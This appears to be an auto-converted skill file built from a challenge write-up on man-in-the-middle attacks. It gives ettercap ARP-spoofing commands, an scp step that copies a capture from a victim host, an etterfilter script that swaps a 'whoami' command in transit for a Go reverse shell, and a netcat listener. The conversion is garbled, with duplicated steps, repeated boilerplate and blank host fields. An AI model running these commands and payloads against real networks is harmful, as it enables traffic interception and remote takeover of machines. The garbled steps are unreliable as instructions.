---
id: challenge-mitm-attack-1e4024
name: mitm attack
description: In the target machine, In your local machine, transfer the ettercap's output file.
category: pwn
triggers: [mitm attack, general, unknown, mitm, attack]
tools: [netcat, file, wireshark]
artifacts: [.log, .pcap]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-42713f99c36e
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# mitm attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-42713f99c36e.json` (`TECH-6B23C82BE0D84F1D`)
**Source validation:** `imported`

## When to use

- mitm attack
- general
- Unknown

## Steps

### 1. Using ARP Spoofing

In the target machine, In your local machine, transfer the ettercap's output file.

```bash
# -T: text only GUI
# -M: man-in-the-middle attack
# -w: write .pcap file
ettercap -T -i eth1 -M arp -w /tmp/ettercap.pcap
ettercap -T -i eth1 -M arp -w /tmp/ettercap.pcap
```

**Expected:** output file.

### 2. Using ARP Spoofing (command 2)

In the target machine, In your local machine, transfer the ettercap's output file.

```bash
scp victim@:/tmp/ettercap.pcap .

# Investigate the file
wireshark ettercap.pcap
```

**Expected:** output file.

### 3. Reverse Shell Via ARP Spoofing

In the target machine, create "whoami.ecf" using Golang. Compile the file using "etterfilter" Open listener on background Disable Firewall for incoming connection Execute "ettercap" command. After a while, you should see "Connection received on \" in the outputs. If so, quit "ettercap" with "q" and switch the opening listener to foreground with "fg". Then you can interecat with the target shell. Documented artifact: // whoami.ecf if (ip.proto == TCP && tcp.src == 4444 && search(DATA.data, "whoami")) { log(DATA.data, "/root/ettercap.log"); replace("whoami", "echo 'package main;import\"os/exec\";import\"net\";func main(){c,_:=net.Dial(\"tcp\",\":6666\");cmd:=exec.Command(\"/bin/sh\");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go &"); msg("###### ETTERFILTER: substituted 'whoami' with reverse shell. ######\n");

**Expected:** outputs.

### 4. Reverse Shell Via ARP Spoofing (command 2)

In the target machine, create "whoami.ecf" using Golang. Compile the file using "etterfilter" Open listener on background Disable Firewall for incoming connection Execute "ettercap" command. After a while, you should see "Connection received on \" in the outputs. If so, quit "ettercap" with "q" and switch the opening listener to foreground with "fg". Then you can interecat with the target shell.

```bash
# Compile the file using etterfilter
etterfilter whoami.ecf -o whoami.ef
```

**Expected:** outputs.

### 5. Reverse Shell Via ARP Spoofing (command 3)

In the target machine, create "whoami.ecf" using Golang. Compile the file using "etterfilter" Open listener on background Disable Firewall for incoming connection Execute "ettercap" command. After a while, you should see "Connection received on \" in the outputs. If so, quit "ettercap" with "q" and switch the opening listener to foreground with "fg". Then you can interecat with the target shell.

```bash
nc -lvnp 6666 &
```

**Expected:** outputs.

## Placeholders to review

`GUI`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
